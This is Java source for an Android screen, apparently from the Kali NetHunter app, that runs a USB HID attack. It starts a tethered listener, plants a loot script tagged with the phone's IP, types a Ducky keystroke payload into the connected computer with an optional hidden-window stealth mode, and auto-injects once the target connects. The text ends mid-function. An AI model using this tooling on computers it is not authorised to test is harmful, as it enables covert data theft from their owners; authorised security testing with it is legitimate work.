package com.offsec.nethunter;

import android.content.Context;
import android.content.SharedPreferences;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.LayoutInflater;
import android.view.Menu;
import android.view.MenuInflater;
import android.view.MenuItem;
import android.view.View;
import android.view.ViewGroup;
import android.widget.ArrayAdapter;
import android.widget.AutoCompleteTextView;
import android.widget.ScrollView;
import android.widget.TextView;

import androidx.activity.result.ActivityResultLauncher;
import androidx.activity.result.contract.ActivityResultContracts;
import androidx.annotation.NonNull;
import androidx.annotation.Nullable;
import androidx.annotation.StringRes;
import androidx.core.view.MenuProvider;
import androidx.core.widget.TextViewCompat;
import androidx.fragment.app.Fragment;
import androidx.recyclerview.widget.LinearLayoutManager;
import androidx.recyclerview.widget.RecyclerView;

import com.google.android.material.bottomsheet.BottomSheetDialog;
import com.google.android.material.dialog.MaterialAlertDialogBuilder;
import com.offsec.nethunter.RecyclerViewAdapter.LootArchiveAdapter;
import com.offsec.nethunter.command.CommandResult;
import com.offsec.nethunter.command.OwnedProcess;
import com.offsec.nethunter.command.RootCommand;
import com.offsec.nethunter.command.ServiceProbe;
import com.offsec.nethunter.command.ServiceStatus;
import com.offsec.nethunter.components.TechEmptyView;
import com.offsec.nethunter.components.TechStatus;
import com.offsec.nethunter.databinding.UsbArchiveContentsDialogBinding;
import com.offsec.nethunter.databinding.UsbArchiveFileItemBinding;
import com.offsec.nethunter.databinding.UsbExfiltrationFragmentBinding;
import com.offsec.nethunter.databinding.UsbLootViewerDialogBinding;
import com.offsec.nethunter.models.LootArchive;
import com.offsec.nethunter.utils.NhPaths;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileOutputStream;
import java.io.FileReader;
import java.io.FileWriter;
import java.io.IOException;
import java.io.InputStream;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.regex.Pattern;

/**
 * USB exfiltration screen (issue #415 rebuild). The console mirrors the exfil
 * log file via the classic 1s root tail poll, rendered into a TechConsoleView
 * with append semantics; the status card and the run bar read REAL state from
 * ServiceProbe monitors (listen.py in the chroot, usbtethering on the host).
 *
 * Start/stop run through RootCommand.runSync on a process-scoped executor
 * instead of the observable RootCommand.run: start.sh leaves the chroot
 * listener and the DHCP tether running as background children, and the
 * observable runner's setsid supervisor TERM/KILLs its whole group once the
 * foreground script exits. runSync has no supervisor, so the daemons survive;
 * in-flight flags are static so rotation cannot double-start an attack.
 */
public class UsbExfiltrationFragment extends Fragment {

    private static final String EXFIL_FILES_DIR = NhPaths.SD_PATH + "/nh_files/usb_exfil/";
    private static final String LOG_FILE = EXFIL_FILES_DIR + "usb_exfil.log";
    private static final String LOOT_DIR = "/sdcard/usb_exfil_loot";
    private static final String PREF_FILE = "com.offsec.nethunter";
    private static final String PREF_STEALTH_MODE = "usb_exfil_stealth_mode";
    private static final String PREF_AUTO_INJECT = "usb_exfil_auto_inject";
    private static final String DEFAULT_RNDIS_IP = "192.168.137.1";

    private static final long POLL_INTERVAL_MS = 1000L;
    private static final int TAIL_LINES = 500;
    private static final int SCRIPT_TIMEOUT_S = 600;
    private static final int INJECT_TIMEOUT_S = 120;
    private static final int QUICK_TIMEOUT_S = 30;
    private static final int LOG_WRITE_TIMEOUT_S = 10;
    private static final int FILE_VIEW_CHAR_LIMIT = 100_000;
    private static final int POLL_FAILURES_FOR_ERROR = 6;

    /** One op at a time, process-scoped so rotation cannot double-fire them. */
    private static final ExecutorService OPS = Executors.newSingleThreadExecutor(r -> {
        Thread thread = new Thread(r, "usb-exfil-ops");
        thread.setDaemon(true);
        return thread;
    });
    /** Log writes only; never queues behind a long attack script. */
    private static final ExecutorService LOG_OPS = Executors.newSingleThreadExecutor(r -> {
        Thread thread = new Thread(r, "usb-exfil-log");
        thread.setDaemon(true);
        return thread;
    });
    private static final AtomicBoolean ATTACK_OP = new AtomicBoolean(false);
    private static final AtomicBoolean INJECT_OP = new AtomicBoolean(false);
    private static final Pattern ANSI = Pattern.compile("\\u001B\\[[0-;]*[a-zA-Z]");

    private UsbExfiltrationFragmentBinding binding;

    private final ServiceProbe.Monitor listenerMonitor = ServiceProbe.monitor("listen.py");
    private final ServiceProbe.Monitor tetherMonitor = ServiceProbe.monitor("usbtethering");
    private ServiceStatus listenerStatus = ServiceStatus.UNKNOWN;
    private ServiceStatus tetherStatus = ServiceStatus.UNKNOWN;

    private boolean attackCommandActive = false;
    private boolean injectActive = false;

    private String selectedLinuxScript = "loot.sh";
    private String selectedWindowsScript = "loot.ps1";
    private int launchKeysSelection = 0;
    private boolean hasAutoInjected = false;
    private volatile String detectedServerIp = DEFAULT_RNDIS_IP;

    private final Handler mainHandler = new Handler(Looper.getMainLooper());
    private Thread pollThread;
    private volatile boolean polling;
    private volatile int pollFailures = 0;

    /** The tail window last rendered; the console mirrors exactly this. */
    private final Object logLock = new Object();
    private final List<String> renderedLines = new ArrayList<>();

    private final ActivityResultLauncher<String[]> pickScriptLauncher =
            registerForActivityResult(new ActivityResultContracts.OpenDocument(), uri -> {
                if (uri == null || getActivity() == null) return;
                final Context context = getActivity().getApplicationContext();
                final boolean linux = binding != null && binding.chipTargetLinux.isChecked();
                final String targetScript = linux ? "loot.sh" : "loot.ps1";
                final String dstPath = EXFIL_FILES_DIR + targetScript;
                LOG_OPS.execute(() -> {
                    try (InputStream in = context.getContentResolver().openInputStream(uri);
                         FileOutputStream out = new FileOutputStream(dstPath)) {
                        byte[] buffer = new byte[8192];
                        int read;
                        while ((read = in.read(buffer)) != -1) {
                            out.write(buffer, 0, read);
                        }
                    } catch (IOException e) {
                        appendLog(context.getString(R.string.nh_exfil_log_custom_error, String.valueOf(e.getMessage())));
                        return;
                    }
                    appendLog(context.getString(R.string.nh_exfil_log_custom_loaded));
                    mainHandler.post(() -> {
                        if (binding == null) return;
                        String customLabel = getString(R.string.nh_exfil_script_custom_loaded);
                        if (linux) {
                            selectedLinuxScript = customLabel;
                            binding.actvLinuxScript.setText(customLabel, false);
                        } else {
                            selectedWindowsScript = customLabel;
                            binding.actvWindowsScript.setText(customLabel, false);
                        }
                    });
                });
            });

    public static UsbExfiltrationFragment newInstance() {
        return new UsbExfiltrationFragment();
    }

    @Nullable
    @Override
    public View onCreateView(@NonNull LayoutInflater inflater, @Nullable ViewGroup container, @Nullable Bundle savedInstanceState) {
        binding = UsbExfiltrationFragmentBinding.inflate(inflater, container, false);
        return binding.getRoot();
    }

    @Override
    public void onViewCreated(@NonNull View view, @Nullable Bundle savedInstanceState) {
        super.onViewCreated(view, savedInstanceState);
        RootCommand.init(requireContext());   // idempotent; foundation owns the canonical call

        // Launch keys dropdown (payload trigger)
        String[] launchKeys = getResources().getStringArray(R.array.nh_exfil_launch_keys);
        ArrayAdapter<String> keysAdapter = new ArrayAdapter<>(requireContext(),
                android.R.layout.simple_list_item_1, launchKeys);
        binding.actvLaunchKeys.setAdapter(keysAdapter);
        binding.actvLaunchKeys.setText(launchKeys[0], false);
        binding.actvLaunchKeys.setOnItemClickListener((parent, v, position, id) -> launchKeysSelection = position);

        // Script dropdowns are filled off-thread (sdcard listing)
        OPS.execute(this::populateScriptDropdowns);

        final String customOption = getString(R.string.nh_exfil_script_custom);
        binding.actvLinuxScript.setOnItemClickListener((parent, v, position, id) -> {
            String selected = (String) parent.getItemAtPosition(position);
            if (selected.equals(customOption)) {
                pickScriptLauncher.launch(new String[]{"*/*"});
            } else {
                selectedLinuxScript = selected;
            }
        });
        binding.actvWindowsScript.setOnItemClickListener((parent, v, position, id) -> {
            String selected = (String) parent.getItemAtPosition(position);
            if (selected.equals(customOption)) {
                pickScriptLauncher.launch(new String[]{"*/*"});
            } else {
                selectedWindowsScript = selected;
            }
        });

        binding.chipGroupTarget.setOnCheckedStateChangeListener((group, checkedIds) -> {
            if (binding == null) return;
            boolean linux = binding.chipTargetLinux.isChecked();
            binding.tilLinuxScript.setVisibility(linux ? View.VISIBLE : View.GONE);
            binding.tilWindowsScript.setVisibility(linux ? View.GONE : View.VISIBLE);
        });

        SharedPreferences prefs = requireActivity().getSharedPreferences(PREF_FILE, Context.MODE_PRIVATE);
        binding.rowStealth.setCheckedQuietly(prefs.getBoolean(PREF_STEALTH_MODE, true));
        binding.rowAutoInject.setCheckedQuietly(prefs.getBoolean(PREF_AUTO_INJECT, true));
        binding.rowStealth.setOnCheckedChangeListener((row, checked) ->
                prefs.edit().putBoolean(PREF_STEALTH_MODE, checked).apply());
        binding.rowAutoInject.setOnCheckedChangeListener((row, checked) ->
                prefs.edit().putBoolean(PREF_AUTO_INJECT, checked).apply());

        binding.btnExfilDucky.setOnClickListener(v -> injectDucky());
        binding.btnViewLoot.setOnClickListener(v -> showLootViewer());
        binding.btnCopyLogs.setOnClickListener(v -> copyLogs());
        binding.consoleEmpty.setDetail(getString(R.string.nh_exfil_console_empty_detail));
        binding.consoleEmpty.setRetryListener(() -> OPS.execute(this::pollOnce));
        updateConsoleEmpty();

        binding.runbar.setOnRunListener(() -> {
            if (listenerStatus == ServiceStatus.ON) {
                stopExfilAttack();
            } else {
                startExfilAttack();
            }
        });
        binding.runbar.setSecondaryListener(this::clearLogs);
        binding.runbar.setStatus(TechStatus.UNKNOWN);

        listenerMonitor.live().observe(getViewLifecycleOwner(), status -> {
            listenerStatus = status;
            if (binding != null) {
                binding.statusListener.setStatus(toTechStatus(status));
                syncRunbar();
            }
        });
        tetherMonitor.live().observe(getViewLifecycleOwner(), status -> {
            tetherStatus = status;
            if (binding != null) {
                binding.statusTether.setStatus(toTechStatus(status));
                syncRunbar();
            }
        });
        syncRunbar();

        // Restore the gateway IP from a previous run so HID injection works
        // even after the screen (or the app) was rotated away.
        OPS.execute(() -> {
            String ip = extractGatewayIpFromLogs();
            if (ip != null) detectedServerIp = ip;
        });

        requireActivity().addMenuProvider(new MenuProvider() {
            @Override
            public void onCreateMenu(@NonNull Menu menu, @NonNull MenuInflater inflater) {
                inflater.inflate(R.menu.kex_menu, menu);
            }

            @Override
            public boolean onMenuItemSelected(@NonNull MenuItem item) {
                if (item.getItemId() == R.id.action_info) {
                    showInfoDialog();
                    return true;
                }
                return false;
            }
        }, getViewLifecycleOwner());
    }

    @Override
    public void onResume() {
        super.onResume();
        // A start/stop that finished while the view was away lost its main-thread post
        // (onDestroyView clears the handler); the static flag is the truth to re-derive from.
        if (!ATTACK_OP.get() && (attackCommandActive || injectActive)) {
            attackCommandActive = false;
            injectActive = false;
        }
        syncRunbar();
        startLogMonitor();
        listenerMonitor.refresh();
        tetherMonitor.refresh();
    }

    @Override
    public void onPause() {
        super.onPause();
        stopLogMonitor();
    }

    @Override
    public void onDestroyView() {
        mainHandler.removeCallbacksAndMessages(null);
        binding = null;
        super.onDestroyView();
    }

    // ---------- Real state ----------

    private static TechStatus toTechStatus(ServiceStatus status) {
        switch (status) {
            case ON: return TechStatus.ON;
            case OFF: return TechStatus.OFF;
            case RUNNING: return TechStatus.RUNNING;
            case ERROR: return TechStatus.ERROR;
            default: return TechStatus.UNKNOWN;
        }
    }

    /** Run bar label and status come from the probe + command state, never button text. */
    private void syncRunbar() {
        if (binding == null) return;
        boolean busy = attackCommandActive || injectActive;
        binding.runbar.setBusy(busy);
        binding.runbar.setRunEnabled(!attackCommandActive);
        boolean active = listenerStatus == ServiceStatus.ON;
        binding.runbar.setRunLabel(active ? R.string.nh_exfil_run_stop : R.string.nh_exfil_run_start);
        if (busy) return;   // keep the starting/stopping/injecting text
        if (listenerStatus == ServiceStatus.ERROR) {
            binding.runbar.setStatus(TechStatus.ERROR, getString(R.string.nh_exfil_state_listener_error));
        } else if (active) {
            binding.runbar.setStatus(TechStatus.RUNNING, getString(R.string.nh_exfil_state_active));
        } else {
            binding.runbar.setStatus(TechStatus.OFF, getString(R.string.nh_exfil_state_idle));
        }
    }

    private void setAttackBusy(@StringRes int statusRes) {
        attackCommandActive = true;
        if (binding != null) {
            binding.runbar.setBusy(true);
            binding.runbar.setRunEnabled(false);
            binding.runbar.setStatusText(statusRes);
        }
    }

    private void finishAttackOp(@StringRes int errorStatusRes) {
        ATTACK_OP.set(false);
        mainHandler.post(() -> {
            attackCommandActive = false;
            if (binding == null) return;
            binding.runbar.setBusy(false);
            binding.runbar.setRunEnabled(true);
            if (errorStatusRes != 0) {
                binding.runbar.setStatus(TechStatus.ERROR, getString(errorStatusRes));
            } else {
                syncRunbar();
            }
            listenerMonitor.refresh();
            tetherMonitor.refresh();
            scheduleDelayedMonitorRefresh();
        });
    }

    /** The chroot listener takes a while to come up; re-probe after it settles. */
    private void scheduleDelayedMonitorRefresh() {
        mainHandler.postDelayed(() -> {
            listenerMonitor.refresh();
            tetherMonitor.refresh();
        }, 10_000L);
        mainHandler.postDelayed(() -> {
            listenerMonitor.refresh();
            tetherMonitor.refresh();
        }, 30_000L);
    }

    // ---------- Start / stop ----------

    private void startExfilAttack() {
        if (ATTACK_OP.getAndSet(true)) return;
        hasAutoInjected = false;
        final boolean linux = binding != null && binding.chipTargetLinux.isChecked();
        final String target = linux ? "lnx" : "win";
        setAttackBusy(R.string.nh_exfil_state_starting);
        appendLog(getString(R.string.nh_exfil_log_starting));

        OPS.execute(() -> {
            Context context = appContext();
            if (context == null) {
                finishAttackOp(0);
                return;
            }

            // The app syncs these files to the sdcard at startup
            if (!new File(EXFIL_FILES_DIR + "listen.py").exists()) {
                appendLog(context.getString(R.string.nh_exfil_log_listen_missing, EXFIL_FILES_DIR));
                appendLog(context.getString(R.string.nh_exfil_log_sync_hint));
                finishAttackOp(R.string.nh_exfil_state_start_failed);
                return;
            }

            String scriptPath = NhPaths.APP_SD_FILES_PATH + "/usb_exfil/start.sh";
            appendLog(context.getString(R.string.nh_exfil_log_executing, scriptPath));
            CommandResult result = RootCommand.runSync(SCRIPT_TIMEOUT_S,
                    "chmod 755 " + scriptPath,
                    "sh " + scriptPath + " " + NhPaths.APP_SCRIPTS_PATH + " " + target);
            appendOutputLines(result.stdout);
            if (!result.isSuccess()) {
                appendLog(result.describeFailure());
                finishAttackOp(R.string.nh_exfil_state_start_failed);
                return;
            }
            appendLog(context.getString(R.string.nh_exfil_log_rndis_active));
            appendLog(context.getString(R.string.nh_exfil_log_listener_starting));

            // Gateway IP the usbtethering script configured; the payload needs it.
            // The tether script logs IP_GW asynchronously, so give it a moment.
            String rndisIp = extractGatewayIpFromLogs();
            for (int attempt = 0; rndisIp == null && attempt < 5; attempt++) {
                try {
                    Thread.sleep(2000L);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                }
                rndisIp = extractGatewayIpFromLogs();
            }
            if (rndisIp == null) {
                appendLog(context.getString(R.string.nh_exfil_log_gateway_default, DEFAULT_RNDIS_IP));
                rndisIp = DEFAULT_RNDIS_IP;
            } else {
                appendLog(context.getString(R.string.nh_exfil_log_gateway_found, rndisIp));
            }
            detectedServerIp = rndisIp;

            String scriptDir = target.equals("lnx") ? "scripts_linux" : "scripts_windows";
            String selectedScript = target.equals("lnx") ? selectedLinuxScript : selectedWindowsScript;
            String targetScript = target.equals("lnx") ? "loot.sh" : "loot.ps1";
            String customOption = context.getString(R.string.nh_exfil_script_custom);
            String customLoaded = context.getString(R.string.nh_exfil_script_custom_loaded);
            if (!selectedScript.equals(customOption) && !selectedScript.equals(customLoaded)) {
                String srcPath = EXFIL_FILES_DIR + scriptDir + "/" + selectedScript;
                String dstPath = EXFIL_FILES_DIR + targetScript;
                RootCommand.runSync(QUICK_TIMEOUT_S, "cp " + OwnedProcess.quote(srcPath)
                        + " " + OwnedProcess.quote(dstPath));
                injectIpIntoScript(dstPath, rndisIp);
                appendLog(context.getString(R.string.nh_exfil_log_using_script, selectedScript));
            } else if (selectedScript.equals(customLoaded)) {
                appendLog(context.getString(R.string.nh_exfil_log_using_custom));
            }

            appendLog(context.getString(R.string.nh_exfil_log_monitoring, LOG_FILE));
            finishAttackOp(0);
        });
    }

    private void stopExfilAttack() {
        if (ATTACK_OP.getAndSet(true)) return;
        setAttackBusy(R.string.nh_exfil_state_stopping);
        appendLog(getString(R.string.nh_exfil_log_stopping));

        OPS.execute(() -> {
            Context context = appContext();
            if (context == null) {
                finishAttackOp(0);
                return;
            }
            String scriptPath = NhPaths.APP_SD_FILES_PATH + "/usb_exfil/stop.sh";
            CommandResult result = RootCommand.runSync(SCRIPT_TIMEOUT_S,
                    "chmod 755 " + scriptPath,
                    "sh " + scriptPath + " " + NhPaths.APP_SCRIPTS_PATH);
            appendOutputLines(result.stdout);
            if (!result.isSuccess()) {
                appendLog(result.describeFailure());
                finishAttackOp(R.string.nh_exfil_state_stop_failed);
                return;
            }
            appendLog(context.getString(R.string.nh_exfil_log_stopped));
            finishAttackOp(0);
        });
    }

    // ---------- Ducky payload (HID injection) ----------

    private void injectDucky() {
        if (binding == null || INJECT_OP.getAndSet(true)) return;
        final boolean linux = binding.chipTargetLinux.isChecked();
        final boolean stealth = binding.rowStealth.isChecked();
        final int keysIndex = launchKeysSelection;

        injectActive = true;
        binding.btnExfilDucky.setEnabled(false);
        binding.runbar.setBusy(true);
        binding.runbar.setStatusText(R.string.nh_exfil_state_injecting);
        appendLog(getString(R.string.nh_exfil_log_injecting,
                getString(linux ? R.string.nh_exfil_target_linux : R.string.nh_exfil_target_windows),
                String.valueOf(stealth)));

        OPS.execute(() -> {
            Context context = appContext();
            if (context == null) {
                finishInject(0);
                return;
            }
            try {
                String launchKeys = keysIndex == 1 ? "CTRL ALT t" : keysIndex == 2 ? "GUI t" : "ALT F2";
                String duckyFilename = linux ? "ducky_linux.txt" : "ducky_windows.txt";
                String duckyScriptPath = EXFIL_FILES_DIR + duckyFilename;
                String tempDuckyPath = EXFIL_FILES_DIR + "ducky_temp.txt";
                String convertedScriptPath = EXFIL_FILES_DIR + "ducky_out.sh";

                if (!new File("/dev/hidg0").exists()) {
                    appendLog(context.getString(R.string.nh_exfil_log_hid_missing));
                    finishInject(R.string.nh_exfil_state_inject_failed);
                    return;
                }

                // Prepare the ducky script: replace placeholders in the template
                StringBuilder content = new StringBuilder();
                try (BufferedReader reader = new BufferedReader(new FileReader(duckyScriptPath))) {
                    String line;
                    while ((line = reader.readLine()) != null) {
                        content.append(line
                                .replace("{{LAUNCH_KEYS}}", launchKeys)
                                .replace("{{WIN_HIDDEN}}", stealth ? "-W Hidden" : "")
                                .replace("{{LNX_HIDE}}", stealth ? " & exit" : "")
                                .replace("{{SERVER_IP}}", detectedServerIp))
                                .append("\n");
                    }
                } catch (IOException e) {
                    appendLog(context.getString(R.string.nh_exfil_log_template_error, String.valueOf(e.getMessage())));
                    finishInject(R.string.nh_exfil_state_inject_failed);
                    return;
                }

                // Reuse the converted payload when the prepared script is unchanged
                boolean cacheValid = false;
                File tempFile = new File(tempDuckyPath);
                File outFile = new File(convertedScriptPath);
                if (tempFile.exists() && outFile.exists() && outFile.length() > 0) {
                    StringBuilder oldContent = new StringBuilder();
                    try (BufferedReader reader = new BufferedReader(new FileReader(tempFile))) {
                        String line;
                        while ((line = reader.readLine()) != null) {
                            oldContent.append(line).append("\n");
                        }
                    } catch (IOException e) {
                        appendLog(context.getString(R.string.nh_exfil_log_cache_error, String.valueOf(e.getMessage())));
                    }
                    if (content.toString().trim().equals(oldContent.toString().trim())) {
                        cacheValid = true;
                    } else {
                        appendLog(context.getString(R.string.nh_exfil_log_cache_changed));
                    }
                } else {
                    appendLog(context.getString(R.string.nh_exfil_log_cache_missing));
                }

                String command;
                if (cacheValid) {
                    appendLog(context.getString(R.string.nh_exfil_log_cache_hit));
                    command = "sh " + OwnedProcess.quote(convertedScriptPath);
                } else {
                    try (FileWriter writer = new FileWriter(tempDuckyPath)) {
                        writer.write(content.toString());
                    } catch (IOException e) {
                        appendLog(context.getString(R.string.nh_exfil_log_payload_error, String.valueOf(e.getMessage())));
                        finishInject(R.string.nh_exfil_state_inject_failed);
                        return;
                    }
                    appendLog(context.getString(R.string.nh_exfil_log_generated, launchKeys));
                    appendLog(context.getString(R.string.nh_exfil_log_converting));
                    command = "sh " + OwnedProcess.quote(NhPaths.APP_SCRIPTS_PATH + "/duckyconverter")
                            + " -i " + OwnedProcess.quote(tempDuckyPath)
                            + " -o " + OwnedProcess.quote(convertedScriptPath)
                            + " -l us && sh " + OwnedProcess.quote(convertedScriptPath);
                }

                appendLog(context.getString(R.string.nh_exfil_log_injecting_run));
                CommandResult result = RootCommand.runSync(INJECT_TIMEOUT_S,
                        "chmod 666 /dev/hidg0 && " + command);
                appendOutputLines(result.stdout);
                if (!result.isSuccess()) {
                    appendLog(result.describeFailure());
                    finishInject(R.string.nh_exfil_state_inject_failed);
                    return;
                }
                appendLog(context.getString(R.string.nh_exfil_log_inject_done));
                finishInject(0);
            } catch (RuntimeException e) {
                appendLog(String.valueOf(e.getMessage()));
                finishInject(R.string.nh_exfil_state_inject_failed);
            }
        });
    }

    private void finishInject(@StringRes int errorStatusRes) {
        INJECT_OP.set(false);
        mainHandler.post(() -> {
            injectActive = false;
            if (binding == null) return;
            binding.btnExfilDucky.setEnabled(true);
            if (errorStatusRes != 0 && !attackCommandActive) {
                binding.runbar.setBusy(false);
                binding.runbar.setStatus(TechStatus.ERROR, getString(errorStatusRes));
            } else {
                syncRunbar();
            }
        });
    }

    // ---------- Log mirror: 1s root tail poll into the console ----------

    private void startLogMonitor() {
        stopLogMonitor();
        polling = true;
        pollThread = new Thread(this::pollLoop, "usb-exfil-poll");
        pollThread.start();
    }

    private void stopLogMonitor() {
        polling = false;
        if (pollThread != null) {
            pollThread.interrupt();
            pollThread = null;
        }
    }

    private void pollLoop() {
        while (polling) {
            try {
                pollOnce();
                Thread.sleep(POLL_INTERVAL_MS);
            } catch (InterruptedException e) {
                return;
            }
        }
    }

    private void pollOnce() {
        CommandResult result = RootCommand.runSync(LOG_WRITE_TIMEOUT_S + 2,
                "tail -n " + TAIL_LINES + " " + LOG_FILE);
        if (!result.isSuccess()) {
            if (!new File(LOG_FILE).exists()) {
                // Fresh install or nothing ever ran: an empty log, not an error
                pollFailures = 0;
                boolean hadLines;
                synchronized (logLock) {
                    hadLines = !renderedLines.isEmpty();
                    renderedLines.clear();
                }
                if (hadLines) {
                    mainHandler.post(() -> renderPolledLines(true, new ArrayList<>(), ""));
                }
                return;
            }
            pollFailures++;
            if (pollFailures == POLL_FAILURES_FOR_ERROR) {
                mainHandler.post(this::updateConsoleEmpty);
            }
            return;
        }
        pollFailures = 0;
        List<String> newLines = splitLogLines(result.stdout);

        final boolean reset;
        final List<String> delta = new ArrayList<>();
        synchronized (logLock) {
            reset = computeTailDelta(renderedLines, newLines, delta);
            if (reset) {
                renderedLines.clear();
                renderedLines.addAll(newLines);
            } else {
                renderedLines.addAll(delta);
            }
            while (renderedLines.size() > TAIL_LINES) {
                renderedLines.remove(0);
            }
        }
        if (!reset && delta.isEmpty()) return;

        final String raw = result.stdout;
        mainHandler.post(() -> renderPolledLines(reset, delta, raw));
    }

    /** Appends only what the tail window grew by; resets when the log rotated or cleared. */
    private static boolean computeTailDelta(List<String> oldLines, List<String> newLines,
                                            List<String> delta) {
        if (newLines.isEmpty()) {
            return !oldLines.isEmpty();
        }
        if (oldLines.isEmpty()) {
            delta.addAll(newLines);
            return true;
        }
        int common = Math.min(oldLines.size(), newLines.size());
        while (common > 0
                && !oldLines.get(oldLines.size() - common).equals(newLines.get(newLines.size() - common))) {
            common--;
        }
        if (common == 0) {
            delta.addAll(newLines);
            return true;
        }
        for (int i = common; i < newLines.size(); i++) {
            delta.add(newLines.get(i));
        }
        return false;
    }

    private static List<String> splitLogLines(String content) {
        List<String> lines = new ArrayList<>();
        if (content == null || content.isEmpty()) return lines;
        for (String line : content.split("\n")) {
            String clean = ANSI.matcher(line).replaceAll("").trim();
            if (!clean.isEmpty()) {
                lines.add(clean);
            }
        }
        return lines;
    }

    private void renderPolledLines(boolean reset, List<String> delta, String raw) {
        if (binding == null) return;
        if (reset) {
            binding.console.setLines(delta);
        } else {
            for (String line : delta) {
                binding.console.appendLine(line);
            }
        }
        updateConsoleEmpty();
        checkAutoInject(raw);
    }

    private void updateConsoleEmpty() {
        if (binding == null) return;
        boolean empty = binding.console.getLines().isEmpty();
        binding.console.setVisibility(empty ? View.GONE : View.VISIBLE);
        binding.consoleEmpty.setVisibility(empty ? View.VISIBLE : View.GONE);
        if (empty) {
            boolean failing = pollFailures >= POLL_FAILURES_FOR_ERROR;
            binding.consoleEmpty.setTone(failing ? TechEmptyView.TONE_ERROR : TechEmptyView.TONE_EMPTY);
            binding.consoleEmpty.setTitle(getString(failing
                    ? R.string.nh_exfil_console_error_title
                    : R.string.nh_exfil_console_empty_title));
            binding.consoleEmpty.setDetail(getString(failing
                    ? R.string.nh_exfil_console_error_detail
                    : R.string.nh_exfil_console_empty_detail));
            binding.consoleEmpty.showRetry(failing);
        }
    }

    /**
     * Waits for "Target ip address" — the DHCP lease being fully assigned
     * (DHCPACK alone appears too early, before the network is ready).
     */
    private void checkAutoInject(String logs) {
        if (binding == null) return;
        if (binding.rowAutoInject.isChecked() && !hasAutoInjected && logs.contains("Target ip address")) {
            hasAutoInjected = true;
            appendLog(getString(R.string.nh_exfil_log_auto_inject));
            mainHandler.postDelayed(this::injectDucky, 2000L);
        }
    }

    /** Narration goes to the log file so the poll (and the mirror) carries it. */
    private void appendLog(String message) {
        String flat = message == null ? "" : message.replace("\r", " ").replace("\n", " ").trim();
        if (flat.isEmpty()) return;
        final String quoted = OwnedProcess.quote(flat);
        Runnable write = () -> RootCommand.runSync(LOG_WRITE_TIMEOUT_S,
                "echo " + quoted + " >> " + LOG_FILE);
        if (Looper.myLooper() == Looper.getMainLooper()) {
            LOG_OPS.execute(write);
        } else {
            write.run();
        }
    }

    private void appendOutputLines(String stdout) {
        if (stdout == null || stdout.isEmpty()) return;
        for (String line : stdout.split("\n")) {
            if (!line.trim().isEmpty()) {
                appendLog(line.trim());
            }
        }
    }

    private void clearLogs() {
        OPS.execute(() -> {
            RootCommand.runSync(LOG_WRITE_TIMEOUT_S, "echo '' > " + LOG_FILE);
            synchronized (logLock) {
                renderedLines.clear();
            }
            mainHandler.post(() -> {
                if (binding == null) return;
                binding.console.clear();
                updateConsoleEmpty();
            });
        });
    }

    private void copyLogs() {
        if (binding == null) return;
        if (binding.console.getLines().isEmpty()) {
            NhPaths.showMessage(requireContext(), getString(R.string.nh_exfil_logs_empty));
            return;
        }
        binding.console.copyToClipboard(requireContext());
    }

    // ---------- Script dropdowns ----------

    private void populateScriptDropdowns() {
        Context context = appContext();
        if (context == null) return;
        final List<String> linuxScripts = listScripts(context, "scripts_linux");
        final List<String> windowsScripts = listScripts(context, "scripts_windows");
        mainHandler.post(() -> {
            if (binding == null) return;
            bindScriptDropdown(binding.actvLinuxScript, linuxScripts, true);
            bindScriptDropdown(binding.actvWindowsScript, windowsScripts, false);
        });
    }

    private List<String> listScripts(Context context, String subdirectory) {
        List<String> scripts = new ArrayList<>();
        File scriptDir = new File(EXFIL_FILES_DIR + subdirectory);
        if (scriptDir.exists() && scriptDir.isDirectory()) {
            File[] files = scriptDir.listFiles();
            if (files != null) {
                for (File file : files) {
                    if (!file.isDirectory() && !file.getName().startsWith(".")) {
                        scripts.add(file.getName());
                    }
                }
            }
        }
        if (scripts.isEmpty()) {
            // Directory not synced yet; offer the shipped default
            scripts.add(subdirectory.equals("scripts_linux") ? "loot.sh" : "loot.ps1");
            appendLog(context.getString(R.string.nh_exfil_log_scripts_missing));
        }
        Collections.sort(scripts);
        scripts.add(context.getString(R.string.nh_exfil_script_custom));
        return scripts;
    }

    private void bindScriptDropdown(AutoCompleteTextView dropdown, List<String> scripts, boolean linux) {
        ArrayAdapter<String> adapter = new ArrayAdapter<>(requireContext(),
                android.R.layout.simple_list_item_1, scripts);
        dropdown.setAdapter(adapter);
        if (!scripts.isEmpty() && !scripts.get(0).equals(getString(R.string.nh_exfil_script_custom))) {
            dropdown.setText(scripts.get(0), false);
            if (linux) {
                selectedLinuxScript = scripts.get(0);
            } else {
                selectedWindowsScript = scripts.get(0);
            }
        }
    }

    // ---------- Loot viewer ----------

    private void showLootViewer() {
        OPS.execute(() -> {
            final List<LootArchive> archives = getLootArchives();
            mainHandler.post(() -> {
                if (binding == null || !isAdded()) return;
                Context context = requireContext();
                UsbLootViewerDialogBinding sheet = UsbLootViewerDialogBinding.inflate(getLayoutInflater());
                final LootArchiveAdapter[] adapterHolder = new LootArchiveAdapter[1];
                adapterHolder[0] = new LootArchiveAdapter(context, archives,
                        new LootArchiveAdapter.LootArchiveListener() {
                            @Override
                            public void onViewArchive(LootArchive archive) {
                                viewArchiveContents(archive);
                            }

                            @Override
                            public void onDeleteArchive(LootArchive archive) {
                                confirmDeleteArchive(archive, archives, adapterHolder[0], sheet);
                            }
                        });
                sheet.rvLootArchives.setLayoutManager(new LinearLayoutManager(context));
                sheet.rvLootArchives.setAdapter(adapterHolder[0]);
                boolean empty = archives.isEmpty();
                sheet.rvLootArchives.setVisibility(empty ? View.GONE : View.VISIBLE);
                sheet.lootEmpty.setVisibility(empty ? View.VISIBLE : View.GONE);
                if (empty) {
                    sheet.lootEmpty.setDetail(getString(R.string.nh_exfil_loot_empty_detail));
                }
                BottomSheetDialog dialog = new BottomSheetDialog(context);
                dialog.setContentView(sheet.getRoot());
                sheet.btnCloseLootViewer.setOnClickListener(v -> dialog.dismiss());
                dialog.show();
            });
        });
    }

    private List<LootArchive> getLootArchives() {
        List<LootArchive> archives = new ArrayList<>();
        File lootDir = new File(LOOT_DIR);
        if (lootDir.exists() && lootDir.isDirectory()) {
            File[] files = lootDir.listFiles();
            if (files != null) {
                for (File file : files) {
                    if (file.isFile() && file.getName().startsWith("loot_")) {
